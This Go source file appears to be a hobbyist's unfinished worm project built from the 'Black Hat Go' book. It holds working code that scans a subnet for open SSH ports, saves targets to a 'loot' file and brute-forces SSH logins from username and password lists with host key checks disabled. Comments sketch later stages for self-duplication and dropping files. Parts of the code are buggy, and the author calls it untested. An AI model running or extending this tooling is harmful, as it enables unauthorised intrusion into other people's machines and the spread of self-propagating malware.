package main

import (
	"bufio"
	_ "bufio"
	"errors"
	"fmt"
	"log"
	"net"
	"os"
	"strconv"
	"time"

	_ "github.com/stacktitan/ldapauth"
	"golang.org/x/crypto/ssh"
)

// TIP <p>To run your code, right-click the code and select <b>Run</b>.</p> <p>Alternatively, click
// the <icon src="AllIcons.Actions.Execute"/> icon in the gutter and select the <b>Run</b> menu item from here.</p>

/*
		Books I'm using:
		- Security With Go
	    - Black Hat Go

		Also, helpful kommands
		- go fmt (reformatting)
		- golint (reports mistakes) (go get -u golang.org/x/lint/golint)
		- go vet (identifies issues with code)
*/
func test(num int) {
	for i := 1; i <= 5; i++ {
		//TIP <p>To start your debugging session, right-click your code in the editor and select the Debug option.</p> <p>We have set one <icon src="AllIcons.Debugger.Db_set_breakpoint"/> breakpoint
		// for you, but you can always add more by pressing <shortcut actionId="ToggleLineBreakpoint"/>.</p>
		fmt.Println("i =", num/i)
	}
}

type MyError string

func (e MyError) Error() string {
	return string(e)
}

func errorHandler(er any) error {
	return errors.New("something bad happened here, check this out: " + er.(string))
}

func strlen(s string, c chan int) {
	c <- len(s)
}

var ip = "192.168.3.219"
var ipAddr = "192.168.3."
var minOctet = 1
var maxOctet = 254
var minPort = 1
var maxPort = 1024
var sshPort = 22
var RDPPort = 455

var urlFilename = "loot/ips.txt"
var userFilename = "lists/users.txt"
var pwFilename = "lists/passwords.txt"

func dumpDetails(ip string, port int, doneChan chan bool, file *os.File) {
	_, err := net.DialTimeout("tcp", ip+":"+strconv.Itoa(port), time.Second)

	// Writing the IP and port to a dedicated file to iterate over once we've gotten their deets
	// This assumes that the func above works fine
	// Once we've got the deets, we go over this for SSH/RDP
	if err == nil {
		byteSlicePortFile := []byte(ip + ":" + strconv.Itoa(port) + "\n")
		bytesWrittenPortFile, err := file.Write(byteSlicePortFile)
		if err != nil {
			log.Fatal(err)
		}
		log.Println("Dump bytes written:", bytesWrittenPortFile)
	}

	doneChan <- true
}

func printUsage() {
	fmt.Println(os.Args[0] + ` - Brute force SSH Password 
 
	Passwords should be separated by newlines. 
	URL should include hostname or ip with port number separated by colon 
 
	Usage: 
	  ` + os.Args[0] + ` <usernamefile> <pwlistfile> <url:port file> 
 
	Example: 
  		` + os.Args[0] + ` users.txt passwords.txt ips.txt 
	`)
}

func checkArgs() (string, string, string) {
	if len(os.Args) != 4 {
		log.Println("Incorrect number of arguments.")
		printUsage()
		os.Exit(1)
	}

	// Username, Password list filename, URL
	// These are all files btw, because I am evil and I scrape info
	return os.Args[1], os.Args[2], os.Args[3]
}

func testSSHAuth(url, username, password string, doneChan chan bool) {
	sshConfig := &ssh.ClientConfig{
		User: username,
		Auth: []ssh.AuthMethod{
			ssh.Password(password),
		},
		// Do not check server key
		HostKeyCallback: ssh.InsecureIgnoreHostKey(),
	}

	_, err := ssh.Dial("tcp", url, sshConfig)
	if err != nil {
		log.Println(err)
	} else {
		log.Println("Success!\nUser: %s\nPassword: %s\n", username,
			password)
		os.Exit(0)
	}

	doneChan <- true
}

func main() {
	//TIP <p>Press <shortcut actionId="ShowIntentionActions"/> when your caret is at the underlined text
	// to see how GoLand suggests fixing the warning.</p><p>Alternatively, if available, click the lightbulb to view possible fixes.</p>

	/*go test(100)
	time.Sleep(2 * time.Second)

	c := make(chan int)
	go strlen("Hai", c)
	go strlen("Goodbai", c)
	x, y := <-c, <-c
	fmt.Println(x, y, x*y)
	time.Sleep(4 * time.Second)

	s := "gopher"
	fmt.Printf("Hello and welcome, %s!\n", s)

	//FYI, later look into cross-compilation & a build cmdlet that works on Windows
	// Look at ch. on files in Black Hat Go
	fmt.Printf("Hello, Black Hat Gophers!\n")

	f := Sonion{"Kris D", "Deltarune"}
	b, _ := json.Marshal(f)
	fmt.Println(string(b))
	json.Unmarshal(b, &f)

	if err := errorHandler(); err != nil {
		fmt.Println(err)
	}*/

	//									   //
	// This is where the real stuff begins //
	//									   //

	//TIP PT 1. Create + Drop file (test)

	// Create file
	newFile, err := os.Create("drop_here/test.txt")

	if err != nil {
		err := errorHandler(err)
		if err != nil {
			return
		}
		log.Fatal(err)
	}
	log.Println(newFile)
	defer newFile.Close()

	// Write bytes to the file
	byteSlice := []byte("Add + Edit\nPooped out this file")
	bytesWritten, err := newFile.Write(byteSlice)
	if err != nil {
		log.Fatal(err)
	}
	log.Println("Bytes written:", bytesWritten)

	// Getting file info
	fileInfo, err := os.Stat("check_here/killswitch.txt")
	if err != nil {
		err := errorHandler(err)
		if err != nil {
			return
		}
		log.Fatal(err)
	}

	fmt.Println("File name: ", fileInfo.Name())
	fmt.Println("File size: ", fileInfo.Size())
	fmt.Println("File Last Modified: ", fileInfo.ModTime())

	// Checking if file exists
	fileInfo2, err := os.Stat("check_here/onswitch.txt")
	if err != nil {
		if os.IsNotExist(err) {
			log.Fatal(err)
		}
	}
	log.Println("File exists, File Name:", fileInfo2.Name())
	//log.Println(fileInfo)

	// Writing to a file
	file1, err := os.OpenFile("check_here/edit.txt", os.O_WRONLY|os.O_TRUNC|os.O_CREATE, 0666)
	if err != nil {
		log.Fatal(err)
	}
	defer file1.Close()

	// Write bytes to the file
	byteSlice2 := []byte("Wrote bytes to here\nWorm wuz here")
	bytesWritten2, err := file1.Write(byteSlice2)
	if err != nil {
		log.Fatal(err)
	}
	log.Println("Bytes written:", bytesWritten2)

	//TIP PT 2a. Scan ports

	// Btw, the stuff down here I can't test because my laptop is being a chump
	doneChannel := make(chan bool)

	// Write open ports to file
	/*portFile, err := os.Create("loot/ports.txt")
	if err != nil {
		err := errorHandler(err)
		if err != nil {
			return
		}
		log.Fatal(err)
	}
	log.Println(portFile)
	defer portFile.Close()*/

	dumpFile, err := os.Create(urlFilename)
	if err != nil {
		err := errorHandler(err)
		if err != nil {
			return
		}
		log.Fatal(err)
	}
	log.Println(dumpFile)
	defer dumpFile.Close()

	// Iterate over a range of IPs, return the port that's open
	for octet := minOctet; octet <= maxOctet; octet++ {
		var fullIP = ipAddr + strconv.Itoa(octet)

		for port := minPort; port <= maxPort; port++ {
			//go testTCPConnection(fullIP, port, doneChannel, portFile) // <- Might not even need this anymore?
			if port == sshPort {
				go dumpDetails(fullIP, port, doneChannel, dumpFile)
			}
		}
	}

	// Wait for routines to finish
	for octet := minOctet; octet <= maxOctet; octet++ {
		for port := minPort; port <= maxPort; port++ {
			<-doneChannel
		}
	}

	//TIP PT 2b. SSH/RDP into ports
	// SSH
	userFilename, pwFilename, urlFilename := checkArgs()

	pwFile, err := os.Open(pwFilename)
	if err != nil {
		log.Fatal(err)
	}
	defer pwFile.Close()

	userFile, err := os.Open(userFilename)
	if err != nil {
		log.Fatal(err)
	}
	defer userFile.Close()

	// Technically we already have dump, but let's reopen it
	urlFile, err := os.Open(urlFilename)
	if err != nil {
		log.Fatal(err)
	}
	defer urlFile.Close()

	pwScanner := bufio.NewScanner(pwFile)
	urlScanner := bufio.NewScanner(urlFile)
	usrScanner := bufio.NewScanner(userFile)

	doneChan := make(chan bool)
	numThreads := 0
	maxThreads := 3

	// Nested for loop hell <3
	// 0 clue if this will work
	for urlScanner.Scan() {
		numThreads++

		url := urlScanner.Text()

		for usrScanner.Scan() {
			usr := usrScanner.Text()

			for pwScanner.Scan() {
				pw := pwScanner.Text()

				go testSSHAuth(url, usr, pw, doneChan)

				if numThreads > maxThreads {
					<-doneChan
					numThreads -= 1
				}
			}
		}
	}

	// RDP or however you get into Windows
	// Honestly I might just skip on out having it go to Windows idc

	//TIP PT 3. Duplication + Send

	//TIP PT 4a. Read files + Functionality/Determination

	//TIP PT 4b. Modify + Drop files
}
